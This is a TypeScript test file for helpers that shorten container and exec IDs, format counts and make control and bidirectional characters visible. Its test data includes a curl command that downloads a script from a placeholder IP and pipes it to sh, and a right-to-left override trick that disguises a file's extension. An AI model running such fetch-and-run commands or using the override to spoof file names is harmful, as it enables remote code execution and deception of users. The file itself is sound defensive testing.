import { describe, expect, it } from 'vitest'
import { commandLine, count, printable, shortContainerId, shortExecId } from './ids'

describe('ids', () => {
  it('shortens an exec ID to an ellipsis and its last 8 characters', () => {
    expect(shortExecId('abcdefghNTI3MTQ=')).toBe('…NTI3MTQ=')
  })

  it('returns an exec ID of 8 characters or fewer whole', () => {
    expect(shortExecId('NTI3MTQ=')).toBe('NTI3MTQ=')
    expect(shortExecId('abc')).toBe('abc')
    expect(shortExecId('')).toBe('')
  })

  it('shortens a container ID to its first 12 characters', () => {
    expect(shortContainerId('9c41d07be2a1f3c5d8e0b7a6c4f2e1d')).toBe('9c41d07be2a1')
    expect(shortContainerId('short')).toBe('short')
  })

  it('joins the binary and its arguments', () => {
    expect(commandLine({ binary: '/bin/sh', args: '' })).toBe('/bin/sh')
    expect(commandLine({ binary: '/bin/sh', args: '-c id' })).toBe('/bin/sh -c id')
  })

  it('groups the digits of a count', () => {
    expect(count(6180)).toBe('6,180')
    expect(count(0)).toBe('0')
    expect(count(1234567)).toBe('1,234,567')
  })
})

describe('printable', () => {
  it('names a bidirectional control instead of obeying it', () => {
    expect(printable('harmless ‮fdp.exe -- and more')).toBe('harmless ⟨U+202E⟩fdp.exe -- and more')
    expect(printable('‪‫‬‭⁦⁧⁨⁩‎‏؜')).toBe(
      '⟨U+202A⟩⟨U+202B⟩⟨U+202C⟩⟨U+202D⟩⟨U+2066⟩⟨U+2067⟩⟨U+2068⟩⟨U+2069⟩⟨U+200E⟩⟨U+200F⟩⟨U+061C⟩',
    )
  })

  it('writes a newline and a tab as escapes and names the other controls', () => {
    expect(printable('first\nsecond\tthird')).toBe('first\\nsecond\\tthird')
    expect(printable('nul\u0000bell\u0007del\u007F')).toBe('nul⟨U+0000⟩bell⟨U+0007⟩del⟨U+007F⟩')
  })

  it('leaves every other character alone', () => {
    expect(printable('/usr/bin/curl -fsSL http://203.0.113.7/x.sh | sh 見 é')).toBe('/usr/bin/curl -fsSL http://203.0.113.7/x.sh | sh 見 é')
    expect(printable('')).toBe('')
  })
})
